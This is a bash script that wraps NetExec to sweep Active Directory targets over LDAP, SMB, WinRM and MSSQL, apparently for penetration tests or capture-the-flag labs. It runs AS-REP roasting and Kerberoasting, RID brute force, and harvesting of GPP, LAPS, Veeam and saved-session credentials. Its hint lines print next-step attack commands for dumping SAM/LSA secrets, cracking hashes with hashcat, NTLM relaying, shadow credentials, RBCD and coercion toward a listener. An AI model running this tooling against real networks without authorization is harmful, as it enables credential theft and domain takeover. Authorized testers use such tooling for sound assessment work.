#!/usr/bin/env bash
#
# nxc-sweep.sh - Run a curated set of NetExec enumeration modules and native
# flags across one or more protocols against a target, in one shot, with
# linpeas-style highlighting and "what to do next" hints on findings.
#
# Read-only / enumeration only. Includes a coercion *check* (coerce_plus with no
# LISTENER -> no callback is ever sent, it just reports which vectors are live).
# No exploits, no file-write modules. Edit the MODULE/NATIVE arrays below to
# change what runs (`nxc <proto> -L` and `nxc <proto> --help` list everything).
#
# Output goes to STDOUT by default. Pass -o <dir> to ALSO save clean (no-color)
# per-protocol logs and roast hashes there. Verified against NetExec 1.5.1.
#
set -euo pipefail

# --------------------------------------------------------------------------- #
# Curated SAFE module lists - edit freely. `nxc <proto> -L` lists all modules.
# Things that became native flags (delegation, pso, signing) live in the
# *_NATIVE arrays further down, not here.
# --------------------------------------------------------------------------- #
LDAP_MODULES=(
  maq                 # ms-DS-MachineAccountQuota
  adcs                # AD CS enrollment servers / templates
  get-desc-users      # passwords/hints in user descriptions
  user-desc           # all object descriptions
  whoami              # what the supplied creds resolve to
  subnets             # AD sites & subnets
  laps                # LAPS passwords readable by this principal
  pre2k               # pre-Windows-2000 computer accounts (LDAP module in 1.5+)
)
SMB_MODULES=(
  gpp_password        # cpassword in SYSVOL Groups.xml
  gpp_autologin       # autologon creds in SYSVOL
  spider_plus         # crawl readable shares (read-only, metadata only)
  enum_av             # installed AV/EDR (can be slow -> guarded by timeout)
  veeam               # Veeam stored creds
  winscp              # WinSCP saved sessions
  putty               # PuTTY saved sessions
  coerce_plus         # auth-coercion vectors -- CHECK only, no LISTENER = no callback
)
WINRM_MODULES=()
MSSQL_MODULES=(
  mssql_priv          # privesc paths on reachable MSSQL
)

# Short, human descriptions shown next to each module in the step line, so the
# output reads "what is this check" instead of a bare module name.
declare -A DESC=(
  [maq]="machine-account quota (RBCD setup)"
  [adcs]="AD CS enrollment servers / templates"
  [get-desc-users]="passwords/hints in user descriptions"
  [user-desc]="all object descriptions"
  [whoami]="what the supplied creds resolve to"
  [subnets]="AD sites & subnets"
  [laps]="LAPS passwords readable by this principal"
  [pre2k]="pre-2000 computer accounts (weak default pw)"
  [gpp_password]="cpassword in SYSVOL Groups.xml"
  [gpp_autologin]="autologon creds in SYSVOL"
  [spider_plus]="crawl readable shares (metadata only)"
  [enum_av]="installed AV/EDR"
  [veeam]="Veeam stored creds"
  [winscp]="WinSCP saved sessions"
  [putty]="PuTTY saved sessions"
  [coerce_plus]="auth-coercion vectors (check only)"
  [mssql_priv]="privesc paths on reachable MSSQL"
)

usage() {
  sed -n '2,12p' "$0" | sed 's/^#\{0,1\} \{0,1\}//'
  cat <<'EOF'

Usage:
  ./nxc-sweep.sh -t <target> [-u user] [-p pass | -H hash] [-d domain] [opts]

  -t  target: host, IP, CIDR, or file of hosts (one per line)   (required)
  -u  username                                                  (default: '')
  -p  password
  -H  NT hash (use instead of -p)
  -d  domain / realm   (use the KERBEROS realm, e.g. pirate.htb, for roasting)
  -P  protocols, comma-separated: ldap,smb,winrm,mssql    (default: ldap,smb)
  -o  ALSO save clean per-proto logs + roast hashes here (default: stdout only)
  -T  per-check timeout in seconds                              (default: 120)
  -M  modules only - skip the native --flag checks
  -k  Kerberos auth (-k)
  -C  disable colors (also honored: NO_COLOR env var)
  -x  extra args passed verbatim to every nxc call (quote them)
  -h  this help

Examples:
  ./nxc-sweep.sh -t 10.10.10.5 -u svc -p 'Passw0rd!' -d corp.local
  ./nxc-sweep.sh -t hosts.txt -u user -H :31d6...  -P ldap,smb,winrm -o loot
  ./nxc-sweep.sh -t 10.10.10.0/24 -P smb            # null-session SMB sweep
EOF
  exit "${1:-0}"
}

# --------------------------------------------------------------------------- #
TARGET=""; USER=""; PASS=""; HASH=""; DOMAIN=""
PROTOCOLS="ldap,smb"; OUTDIR=""; MODULES_ONLY=0; KERBEROS=0; USE_COLOR=1
TIMEOUT=120; EXTRA=()

while getopts ":t:u:p:H:d:P:o:x:T:MkCh" opt; do
  case "$opt" in
    t) TARGET=$OPTARG ;;
    u) USER=$OPTARG ;;
    p) PASS=$OPTARG ;;
    H) HASH=$OPTARG ;;
    d) DOMAIN=$OPTARG ;;
    P) PROTOCOLS=$OPTARG ;;
    o) OUTDIR=$OPTARG ;;
    T) TIMEOUT=$OPTARG ;;
    x) read -r -a EXTRA <<< "$OPTARG" ;;
    M) MODULES_ONLY=1 ;;
    k) KERBEROS=1 ;;
    C) USE_COLOR=0 ;;
    h) usage 0 ;;
    :) echo "error: -$OPTARG needs an argument" >&2; usage 1 ;;
    \?) echo "error: unknown flag -$OPTARG" >&2; usage 1 ;;
  esac
done

[ -z "$TARGET" ] && { echo "error: -t <target> is required" >&2; usage 1; }
command -v nxc >/dev/null 2>&1 || { echo "error: nxc (NetExec) not found in PATH" >&2; exit 1; }
[ -t 1 ] || USE_COLOR=0
[ -n "${NO_COLOR:-}" ] && USE_COLOR=0
if [ -n "$OUTDIR" ]; then mkdir -p "$OUTDIR"; fi

# Colors -------------------------------------------------------------------- #
if [ "$USE_COLOR" -eq 1 ]; then
  RST=$'\e[0m'; CRIT=$'\e[1;91m'; WARN=$'\e[1;93m'
  INFO=$'\e[1;96m'; HDR=$'\e[1;95m'; HINT=$'\e[1;92m'
  DIM=$'\e[90m'; BOLD=$'\e[1m'
else
  RST=''; CRIT=''; WARN=''; INFO=''; HDR=''; HINT=''; DIM=''; BOLD=''
fi

# Roast flags need a file target. Save into OUTDIR if given, else a temp dir we
# clean up on exit (hashes still print to stdout, so nothing is lost).
if [ -n "$OUTDIR" ]; then
  ROAST_DIR="$OUTDIR"
else
  ROAST_DIR="$(mktemp -d)"
  trap 'rm -rf "$ROAST_DIR"' EXIT
fi

# Native --flags (current names in NetExec 1.5.x). ENUM is NTLM-safe; ROAST
# needs a correct Kerberos realm and is run isolated so a realm error can't
# kill the rest of the LDAP checks.
LDAP_NATIVE=(
  --find-delegation
  --trusted-for-delegation
  --password-not-required
  --admin-count
  --groups
  --pso
  --gmsa
  --dc-list
)
LDAP_ROAST=(
  --asreproast "$ROAST_DIR/asrep.txt"
  --kerberoasting "$ROAST_DIR/kerb.txt"
)
SMB_NATIVE=(--shares --users --pass-pol --rid-brute)

build_auth() {
  AUTH=("$TARGET")
  [ -n "$DOMAIN" ] && AUTH+=(-d "$DOMAIN")
  AUTH+=(-u "$USER")               # empty string -> null/anonymous session
  if [ -n "$HASH" ]; then
    AUTH+=(-H "$HASH")
  else
    AUTH+=(-p "$PASS")             # empty PASS is a valid empty-password attempt
  fi
  [ "$KERBEROS" -eq 1 ] && AUTH+=(-k)
  [ "${#EXTRA[@]}" -gt 0 ] && AUTH+=("${EXTRA[@]}")
  return 0   # never let a false trailing test trip `set -e` on the caller
}
build_auth

# Strip NetExec/impacket rich tracebacks and BloodHound-db spam so a single
# Kerberos error doesn't bury the useful output.
denoise() {
  grep -avE '[│╭╮╰╯❱]|Account not found in the BloodHound database' || true
}

# linpeas-style whole-line highlighter: critical=red, check-this=yellow,
# success=green, failure=grey.
colorize() {
  if [ "$USE_COLOR" -ne 1 ]; then cat; return 0; fi
  awk '
    { l=$0 }
    l ~ /Pwn3d!|[Vv]ulnerable|ESC[0-9]|\$krb5(tgs|asrep)|cpassword|UNCONSTRAINED/ {
        printf "\033[1;91m%s\033[0m\n", l; next }
    l ~ /signing *: *(False|None)|GenericAll|GenericWrite|WriteDacl|WriteOwner|AddKeyCredentialLink|WRITE|DONT_REQ_PREAUTH|password-not-required|PASSWD_NOTREQD|LAPS|TRUSTED_TO_AUTH|MachineAccountQuota: *[1-9]/ {
        printf "\033[1;93m%s\033[0m\n", l; next }
    l ~ /\[\+\]/ { printf "\033[1;92m%s\033[0m\n", l; next }
    l ~ /\[-\]/  { printf "\033[90m%s\033[0m\n",   l; next }
    { print l }'
}

# Inspect a check's output for high-signal findings and print next-step hints.
# Each unique hint is shown only once per run to avoid repeating on every check.
declare -A SEEN_HINTS=()
FINDINGS=()
scan() {
  local out=$1
  hint() {
    [ -n "${SEEN_HINTS[$*]:-}" ] && return 0
    SEEN_HINTS[$*]=1
    FINDINGS+=("$*")
    printf '%b\n' "${HINT}  ┗━► $*${RST}"
  }
  grep -qi  'Pwn3d!'                          <<<"$out" && hint "ADMIN on host -> dump creds: nxc smb <t> -u .. -p .. --sam --lsa  (or secretsdump.py)"
  grep -q   '\$krb5asrep'                      <<<"$out" && hint "AS-REP hash -> crack: hashcat -m 18200 hash.txt rockyou.txt"
  grep -q   '\$krb5tgs'                        <<<"$out" && hint "Kerberoast hash -> crack: hashcat -m 13100 hash.txt rockyou.txt"
  grep -qi  'cpassword'                        <<<"$out" && hint "GPP cpassword -> decrypt: gpp-decrypt <blob>  (AES key is public)"
  grep -qiE 'ESC[0-9]+'                         <<<"$out" && hint "ADCS template vuln -> certipy find -vulnerable, then certipy req (see ESCx)"
  grep -qiE 'PKI Enrollment Server|Found CN'   <<<"$out" && hint "AD CS present -> certipy find -vulnerable -u <u>@<dom> -p <p> -dc-ip <ip> -stdout"
  grep -qiE 'signing *: *(False|None)'         <<<"$out" && hint "Signing OFF -> relay: ntlmrelayx.py -t ldap://<dc> -smb2support --delegate-access"
  grep -qiE 'GenericAll|GenericWrite|WriteDacl|WriteOwner|AddKeyCredentialLink|\bWRITE\b' <<<"$out" && hint "Writable ACL -> shadow creds (certipy shadow auto) / targeted kerberoast / RBCD"
  grep -qiE 'DONT_REQ_PREAUTH|password-not-required|PASSWD_NOTREQD' <<<"$out" && hint "AS-REP roastable / no-preauth acct -> nxc ldap <t> --asreproast hash.txt"
  grep -qiE 'UNCONSTRAINED'                    <<<"$out" && hint "Unconstrained deleg -> coerce DC auth + capture TGT (krbrelayx / printerbug)"
  grep -qiE 'VULNERABLE, *(DFSCoerce|ShadowCoerce|PetitPotam|Printerbug|MSEven)' <<<"$out" && hint "Coercion vector live (this was a CHECK, no callback sent) -> point auth at a relay/listener: nxc smb <t> -M coerce_plus -o LISTENER=<you> + ntlmrelayx/krbrelayx (ESC8 or unconstrained-deleg host)"
  grep -qiE 'MachineAccountQuota: *[1-9]'      <<<"$out" && hint "MAQ>0 -> add a computer (addcomputer.py) to set up RBCD"
  grep -qiE 'ms-MCS-AdmPwd|msLAPS'             <<<"$out" && hint "LAPS readable -> creds are right there; use with nxc smb --local-auth"
  grep -qi  'KDC_ERR_WRONG_REALM'              <<<"$out" && hint "Wrong realm -> re-run roasting with -d <real-kerberos-realm> (see SMB banner domain)"
  return 0
}

# Core: run one nxc invocation, denoise, colorize to stdout, save clean, scan.
run_check() {                       # proto, nxc-args...
  local proto=$1; shift
  local out rc
  out="$(timeout "$TIMEOUT" nxc "$proto" "${AUTH[@]}" "$@" 2>&1)" && rc=0 || rc=$?
  [ "$rc" -eq 124 ] && out="${out}"$'\n'"[timeout] check exceeded ${TIMEOUT}s and was killed"
  out="$(printf '%s\n' "$out" | denoise)"
  printf '%s\n' "$out" | colorize
  [ -n "$OUTDIR" ] && printf '%s\n' "$out" >> "$OUTDIR/$proto.txt"
  scan "$out"
  return 0
}

section() {                         # proto-name
  printf '%b\n' "\n${HDR}━━━━━━━━━━━ ${1^^} ${DIM}@ ${TARGET}${RST} ${HDR}━━━━━━━━━━━${RST}"
}
step()    { printf '%b\n' "${INFO}▸ $1${RST}"; }

run_modules() {                     # proto, array-name
  local proto=$1; local -n modules=$2; local m
  for m in "${modules[@]}"; do
    step "module ${BOLD}${m}${RST}${DESC[$m]:+ ${DIM}— ${DESC[$m]}}${RST}"
    run_check "$proto" -M "$m"
  done
}

# ---- config banner: makes "what / where / how" obvious at a glance --------- #
if [ -z "$USER" ]; then           who="${DIM}(null session)${RST}"
else                              who="$USER"; fi
if   [ -n "$HASH" ]; then         creds="hash ${HASH:0:13}…"
elif [ -n "$PASS" ]; then         creds="password set"
else                              creds="${DIM}(empty password)${RST}"; fi
[ "$KERBEROS" -eq 1 ] && creds="$creds ${DIM}+kerberos${RST}"
out_to="${OUTDIR:+$OUTDIR/}"; [ -z "$out_to" ] && out_to="${DIM}stdout only${RST}"
printf '%b\n' "${HDR}┏━━ nxc-sweep ━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━${RST}"
printf '%b\n' "${HDR}┃${RST} ${BOLD}target${RST}    : ${TARGET}"
printf '%b\n' "${HDR}┃${RST} ${BOLD}auth${RST}      : ${who} : ${creds}"
printf '%b\n' "${HDR}┃${RST} ${BOLD}domain${RST}    : ${DOMAIN:-${DIM}(none)${RST}}"
printf '%b\n' "${HDR}┃${RST} ${BOLD}protocols${RST} : ${PROTOCOLS}"
printf '%b\n' "${HDR}┃${RST} ${BOLD}timeout${RST}   : ${TIMEOUT}s per check"
printf '%b\n' "${HDR}┃${RST} ${BOLD}output${RST}    : ${out_to}"
printf '%b\n' "${HDR}┗━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━${RST}"
IFS=',' read -r -a WANTED <<< "$PROTOCOLS"
for proto in "${WANTED[@]}"; do
  case "$proto" in
    ldap)
      section ldap
      if [ "$MODULES_ONLY" -eq 0 ]; then
        step "native enum (delegation, pso, admin-count, gmsa, ...)"
        run_check ldap "${LDAP_NATIVE[@]}"
        step "roasting (asreproast + kerberoasting)"
        run_check ldap "${LDAP_ROAST[@]}"
      fi
      run_modules ldap LDAP_MODULES
      ;;
    smb)
      section smb
      [ "$MODULES_ONLY" -eq 0 ] && { step "native (shares, users, pass-pol, rid-brute)"; run_check smb "${SMB_NATIVE[@]}"; }
      run_modules smb SMB_MODULES
      ;;
    winrm)
      section winrm
      run_modules winrm WINRM_MODULES
      ;;
    mssql)
      section mssql
      run_modules mssql MSSQL_MODULES
      ;;
    *) echo "warn: unknown protocol '$proto', skipping" >&2 ;;
  esac
done

# ---- findings recap: everything actionable in one place, no scrolling ----- #
printf '%b\n' "\n${HDR}┏━━ findings — what to do next ━━━━━━━━━━━━━━━━${RST}"
if [ "${#FINDINGS[@]}" -eq 0 ]; then
  printf '%b\n' "${HDR}┃${RST} ${DIM}nothing high-signal flagged — skim the raw output above${RST}"
else
  printf '%b\n' "${HDR}┃${RST} ${BOLD}${#FINDINGS[@]} lead(s):${RST}"
  for f in "${FINDINGS[@]}"; do
    printf '%b\n' "${HDR}┃${RST} ${HINT}•${RST} $f"
  done
fi
printf '%b\n' "${HDR}┗━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━${RST}"

printf '%b\n' "\n${INFO}then map the graph & ADCS:${RST}"
printf '%b\n' "  ${DIM}bloodhound-python -u <u> -p <p> -d ${DOMAIN:-<domain>} -ns <dc-ip> -c All --zip${RST}"
printf '%b\n' "  ${DIM}certipy find -u <u>@${DOMAIN:-<domain>} -p <p> -dc-ip <dc-ip> -vulnerable -stdout${RST}"
[ -n "$OUTDIR" ] && printf '%b\n' "${INFO}saved logs -> ${OUTDIR}/${RST}"
exit 0
